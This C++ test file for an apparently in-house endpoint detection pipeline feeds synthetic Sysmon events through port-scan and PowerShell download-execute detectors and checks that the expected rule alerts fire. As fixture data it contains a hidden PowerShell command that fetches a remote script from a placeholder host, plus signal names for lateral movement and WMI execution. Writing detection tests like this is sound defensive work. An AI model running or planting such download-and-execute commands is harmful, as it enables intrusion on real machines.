#include <windows.h>

#include <cstdio>
#include <stdexcept>
#include <string>
#include <vector>

#include "edr_event.h"
#include "event_bus.h"
#include "port_scan_detector.h"
#include "powershell_download_execute_detector.h"
#include "rule_engine.h"
#include "sysmon_parser.h"

using namespace edr;
#define CHECK(x) do { if (!(x)) throw std::runtime_error( \
    std::string("line ") + std::to_string(__LINE__) + ": " + #x); } while (0)

namespace {
constexpr uint64_t kSecond = 10000000ULL;
constexpr uint64_t kBase = 134000000000000000ULL;

Event Native(unsigned id, const std::wstring& data, uint64_t second) {
    const auto xml = L"<Event><System><Provider Name='Microsoft-Windows-Sysmon'/>"
        L"<EventID>" + std::to_wstring(id) + L"</EventID><Version>5</Version>"
        L"<TimeCreated SystemTime='2026-10-25T01:00:00.0000000Z'/>"
        L"<Channel>Microsoft-Windows-Sysmon/Operational</Channel></System>"
        L"<EventData>" + data + L"</EventData></Event>";
    Event event;
    CHECK(ParseSysmonXml(xml, event));
    event.ts100ns = kBase + second * kSecond;
    event.fields[field::kEndpointId] = "endpoint-one";
    return event;
}

Event Network(unsigned port, uint64_t second) {
    return Native(3, L"<Data Name='ProcessId'>4200</Data>"
        L"<Data Name='ProcessGuid'>{12345678-1234-1234-1234-123456789abc}</Data>"
        L"<Data Name='Image'>C:\\Tools\\scanner.exe</Data>"
        L"<Data Name='Protocol'>tcp</Data><Data Name='SourceIp'>10.0.0.5</Data>"
        L"<Data Name='SourcePort'>55001</Data><Data Name='DestinationIp'>10.0.0.8</Data>"
        L"<Data Name='DestinationPort'>" + std::to_wstring(port) + L"</Data>", second);
}

Event PowerShell(unsigned child, const wchar_t* parentGuid, uint64_t second) {
    return Native(1, L"<Data Name='ProcessId'>" + std::to_wstring(child) + L"</Data>"
        L"<Data Name='ProcessGuid'>{22345678-1234-1234-1234-12345678" +
        std::to_wstring(child) + L"}</Data>"
        L"<Data Name='Image'>C:\\Windows\\System32\\powershell.exe</Data>"
        L"<Data Name='ParentProcessId'>500</Data>"
        L"<Data Name='ParentImage'>C:\\Tools\\parent.exe</Data>"
        L"<Data Name='ParentProcessGuid'>" + std::wstring(parentGuid) + L"</Data>"
        L"<Data Name='CommandLine'>powershell -w hidden iwr https://example.test/" +
        std::to_wstring(child) + L".ps1</Data>", second);
}

class Pipeline final : public ISink {
public:
    explicit Pipeline(const char* rules) {
        engine.LoadFromFile(rules);
        engine.SetAlertCallback([this](const Alert& alert) {
            if (alert.ruleId == "EDR-294" || alert.ruleId == "EDR-300") {
                CHECK(alert.action == "alert");
                hits.push_back(alert.ruleId);
            }
        });
        bus.Start(this);
    }
    ~Pipeline() { bus.Stop(); }
    void OnEvent(const Event& original) override {
        auto event = original;
        if (PortScanDetector::Inspects(event.type)) ports.Enrich(event);
        if (PowerShellDownloadExecuteDetector::Inspects(event.type)) scripts.Enrich(event);
        engine.OnEvent(event);
    }
    void Push(Event event) { CHECK(bus.Push(event)); ++submitted; }
    void Finish() {
        bus.Stop();
        const auto stats = bus.SnapshotStats();
        CHECK(stats.consumed == submitted);
        CHECK(stats.consumerFailed == 0);
        CHECK(bus.DroppedCount() == 0);
    }
    PortScanDetector ports{true, 30, 32, 5};
    PowerShellDownloadExecuteDetector scripts{true, 300, 32, 3};
    RuleEngine engine;
    std::vector<std::string> hits;
    EventBus bus{128};
    size_t submitted = 0;
};

void TestPortWindows(const char* rules) {
    Pipeline pipeline(rules);
    // No 30 second window contains five distinct ports.
    for (unsigned i = 0; i < 5; ++i) pipeline.Push(Network(10 + i, i * 10));
    // A fast burst reaches threshold; all of its ports later age out while
    // a single destination remains active. Another burst must rearm.
    for (unsigned i = 0; i < 5; ++i) pipeline.Push(Network(100 + i, 100 + i));
    pipeline.Push(Network(100, 125));
    pipeline.Push(Network(100, 145));
    for (unsigned i = 0; i < 4; ++i) pipeline.Push(Network(200 + i, 146 + i));
    pipeline.Finish();
    CHECK(pipeline.hits == std::vector<std::string>({"EDR-294", "EDR-294"}));
}

void TestParentInstances(const char* rules) {
    constexpr auto first = L"{aaaaaaaa-1234-1234-1234-123456789abc}";
    constexpr auto second = L"{bbbbbbbb-1234-1234-1234-123456789abc}";
    Pipeline pipeline(rules);
    pipeline.Push(PowerShell(5001, first, 1));
    pipeline.Push(PowerShell(5002, second, 2));
    pipeline.Push(PowerShell(5003, second, 3));
    pipeline.Finish();
    CHECK(pipeline.hits.empty());

    Pipeline positive(rules);
    for (unsigned i = 0; i < 3; ++i) positive.Push(PowerShell(5100 + i, first, i));
    positive.Finish();
    CHECK(positive.hits == std::vector<std::string>({"EDR-300"}));

    // An exact PID + creation time describes the same physical parent across
    // providers; opaque GUID-like identities remain provider scoped.
    Pipeline exact(rules);
    for (unsigned i = 0; i < 3; ++i) {
        auto event = PowerShell(5200 + i, first, i);
        event.parentProcessIdentity = "500@134000000000000000";
        event.source = i == 1 ? "etw" : "sysmon";
        event.fields[field::kSource] = event.source;
        exact.Push(std::move(event));
    }
    exact.Finish();
    CHECK(exact.hits == std::vector<std::string>({"EDR-300"}));
}
void TestSignalSpecificRules(const char* rules) {
    RuleEngine engine;
    engine.LoadFromFile(rules);
    std::vector<std::string> hits;
    engine.SetAlertCallback([&](const Alert& alert) { hits.push_back(alert.ruleId); });
    auto verify = [&](const std::string& stem, const std::string& signals,
                      std::vector<std::string> expected) {
        Event e;
        e.fields[stem + "_score"] = "80";
        if (!signals.empty()) e.fields[stem + "_signals"] = signals;
        hits.clear();
        engine.OnEvent(e);
        CHECK(hits == expected);
    };
    for (const auto* stem : {"reg_modify","wmi_exec","local_collect","lateral_transfer"})
        verify(stem, "", {});
    verify("reg_modify", "uac_enablelua", {"EDR-416"});
    verify("reg_modify", "lsa_nolmhash,smb_requiresecuritysignature", {"EDR-417","EDR-418"});
    verify("wmi_exec", "ps_invoke_create", {"EDR-421"});
    verify("wmi_exec", "wmic_process_call_create,win32_processstartup_hidden", {"EDR-420","EDR-422"});
    verify("local_collect", "profile_enumeration,archive_packaging", {"EDR-425"});
    verify("lateral_transfer", "share_transfer_exec,multi_host_breadth", {"EDR-432","EDR-433"});
    verify("lateral_transfer", "not_remote_exec", {});
}
} // namespace

int main(int argc, char** argv) {
    try {
        CHECK(argc == 2);
        TestSignalSpecificRules(argv[1]);
        TestPortWindows(argv[1]);
        TestParentInstances(argv[1]);
        std::puts("native XML -> EventBus -> detection -> production rule delivery passed");
        return 0;
    } catch (const std::exception& error) {
        std::fprintf(stderr, "%s\n", error.what());
        return 1;
    }
}
